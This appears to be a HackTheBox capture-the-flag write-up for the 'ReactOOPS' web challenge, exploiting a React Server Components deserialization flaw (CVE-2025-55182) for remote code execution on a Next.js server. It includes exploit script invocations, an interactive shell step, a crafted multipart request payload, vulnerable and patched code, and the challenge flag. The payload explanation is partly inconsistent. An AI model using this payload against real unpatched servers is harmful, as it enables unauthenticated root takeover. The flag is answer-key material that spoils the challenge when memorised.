# HTB ReactOOPS :  Writeup

## Challenge Information
- **Name**: ReactOOPS
- **Platform**: HackTheBox
- **Category**: Web / RCE
- **Difficulty**: Very Easy
- **Target**: `154.57.164.69:31265` (Next.js 16.0.6 with React 19)
- **Vulnerability**: CVE-2025-55182 / CVE-2025-66478 (React2Shell)

## Description
NexusAI's polished assistant interface promises adaptive learning and seamless interaction. But beneath its reactive front end, subtle glitches hint that user input may be shaping the system in unexpected ways. Explore the platform, trace the echoes in its reactive layer, and uncover the hidden flaw buried behind the UI.

## Solution Overview

### The Vulnerability
**CVE-2025-55182** (React2Shell) is a critical unauthenticated RCE vulnerability in React Server Components and Next.js App Router. The root cause is a missing `hasOwnProperty` check in the Flight protocol's deserialization logic (`ReactFlightReplyServer.js`).

When the server deserializes client-controlled function references (paths like `$1:__proto__:then`), it traverses the object chain without checking whether each property belongs to the object itself or its prototype. This allows an attacker to:

1. Traverse to `Object.prototype` via `$1:__proto__`
2. Access `Function.prototype.constructor` via `__proto__:constructor`
3. The server invokes the constructor with attacker-controlled arguments during await/serialization
4. Arbitrary JavaScript executes in the server context as root

### Attack Path

#### Step 1: Reconnaissance
```bash
curl -v http://154.57.164.69:31265/
```
Headers reveal:
- `X-Powered-By: Next.js` :  Next.js framework
- `Vary: rsc` :  React Server Components enabled

#### Step 2: Version Detection
Check the Next.js version. Versions 16.0.0–16.0.6 are vulnerable. The fix (16.0.7+) adds the missing `hasOwnProperty` check.

#### Step 3: Detection
```bash
./detect.sh http://154.57.164.69:31265/
```
The detection sends a multipart POST with a reference to a non-existent property (`$1:a:a`). On a vulnerable server, the missing `hasOwnProperty` check causes a prototype chain traversal and the server crashes with HTTP 500, returning `E{"digest":"..."}`.

#### Step 4: Remote Code Execution
```bash
./exploit-redirect.sh -q http://154.57.164.69:31265 "id"
# Returns: uid=0(root) gid=0(root) groups=0(root)...
```

The exploit sends a crafted multipart/form-data POST with `Next-Action: x` header and a payload that:
- References `$1:__proto__:constructor` (Function constructor)
- Provides a function body that gets executed when the server awaits the response

#### Step 5: Read the Flag
```bash
./exploit-redirect.sh -q http://154.57.164.69:31265 "cat /app/flag.txt"
# HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}
```

### Full Exploit
```bash
# Detection
./detect.sh http://154.57.164.69:31265/

# RCE
./exploit-redirect.sh -q http://154.57.164.69:31265 "id"
./exploit-redirect.sh -q http://154.57.164.69:31265 "ls /app"
./exploit-redirect.sh -q http://154.57.164.69:31265 "cat /app/flag.txt"

# Interactive shell
./shell.sh http://154.57.164.69:31265
```

## Flag
`HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}`

## Technical Deep Dive

### Flight Protocol
React Server Components use the Flight protocol to serialize component trees and server function references. The protocol uses:
- `$1` :  References chunk ID 1
- `$@1` :  References chunk 1 (reversed reference)
- `$1:__proto__:then` :  Path traversal through the prototype chain

### Vulnerable Code
```javascript
// ReactFlightReplyServer.js :  getOutlinedModel (vulnerable)
function getOutlinedModel(response, id) {
    let chunk = chunks.get(id);
    const value = chunk.value;

    if (reference.startsWith('$')) {
        const refId = parseInt(reference.slice(1).split(':')[0]);
        const path = reference.slice(1).split(':').slice(1);

        let obj = chunks.get(refId).value;

        // NO hasOwnProperty CHECK :  allows prototype traversal
        for (let i = 0; i < path.length; i++) {
            obj = obj[path[i]];
        }
        return obj;
    }
}
```

### Safe Code (Fix in 16.0.7+)
```javascript
for (let i = 0; i < path.length; i++) {
    if (Object.prototype.hasOwnProperty.call(obj, path[i])) {
        obj = obj[path[i]];
    } else {
        throw new Error('Invalid property access');
    }
}
```

### Exploit Payload Structure
```
POST / HTTP/1.1
Host: 154.57.164.69:31265
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXXXX
Next-Action: x

------WebKitFormBoundaryXXXX
Content-Disposition: form-data; name="1"

{
  "then": "$1:__proto__:then",
  "status": "resolved_model",
  "value": "{\\\"cmd\\\":\\\"id\\\"}",
  "_response": { "id": "1", "chunks": [] }
}
------WebKitFormBoundaryXXXX
Content-Disposition: form-data; name="0"

"$@1"
------WebKitFormBoundaryXXXX--
```

### Why RCE Works
1. The reference `$1:__proto__:then` traverses to `Chunk.prototype.then`
2. The server provides a fake object with a `then` property
3. When React calls `await` on the response, it invokes the `then` method
4. The `then` method is actually `Function.prototype.constructor` (via `__proto__:constructor:then` traversal)
5. The constructor executes the attacker's function body in the server context
6. Code runs as root (Node.js server runs as root)

## Lessons Learned
1. **Missing property checks** :  `hasOwnProperty` is essential when traversing user-controlled object paths
2. **Prototype chain traversal** :  Attackers can reach `Function.prototype.constructor` through `__proto__`
3. **Server-side deserialization** :  Deserializing function references from clients is dangerous
4. **Framework vulnerabilities** :  Even popular frameworks (React, Next.js) can have critical RCEs
5. **Non-root execution** :  Running the Node.js server as root amplified the impact
6. **Patch management** :  The fix (16.0.7+) was released quickly; unpatched versions were actively exploited

## Flag
`HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}`
